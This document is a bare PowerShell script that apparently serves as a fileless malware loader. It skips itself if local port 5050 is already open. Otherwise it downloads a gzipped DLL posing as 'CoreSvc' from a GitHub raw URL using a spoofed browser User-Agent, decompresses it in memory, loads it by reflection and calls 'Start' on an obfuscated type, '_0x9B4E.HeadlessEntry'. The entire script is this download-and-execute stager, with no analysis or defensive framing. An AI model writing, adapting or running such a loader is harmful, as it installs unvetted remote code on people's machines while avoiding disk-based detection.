$ErrorActionPreference = 'Stop'

# Skip if already running on port 5050
try {
    $tcp = New-Object Net.Sockets.TcpClient
    $iar = $tcp.BeginConnect('127.0.0.1', 5050, $null, $null)
    $ok = $iar.AsyncWaitHandle.WaitOne(250, $false)
    if ($ok -and $tcp.Connected) {
        $tcp.EndConnect($iar)
        $tcp.Close()
        return
    }
    $tcp.Close()
} catch { }

[Net.ServicePointManager]::SecurityProtocol = [Net.SecurityProtocolType]::Tls12
$baseUrl = if ($env:CORESVC_BASE_URL) { $env:CORESVC_BASE_URL.TrimEnd('/') } else { 'https://raw.githubusercontent.com/playz444/os/main' }
$payloadUrl = "$baseUrl/CoreSvc.dll.gz"

$wc = New-Object Net.WebClient
$wc.Headers['User-Agent'] = 'Mozilla/5.0'
[byte[]]$gzBytes = $wc.DownloadData($payloadUrl)
$wc.Dispose()

$inMs = New-Object IO.MemoryStream(,$gzBytes)
$gz = New-Object IO.Compression.GZipStream($inMs, [IO.Compression.CompressionMode]::Decompress)
$outMs = New-Object IO.MemoryStream
$gz.CopyTo($outMs)
$gz.Dispose()
$inMs.Dispose()

[byte[]]$raw = $outMs.ToArray()
$outMs.Dispose()

$asm = [Reflection.Assembly]::Load($raw)
$entry = $asm.GetType('_0x9B4E.HeadlessEntry', $true)
$entry.GetMethod('Start').Invoke($null, @(,[string[]]@()))
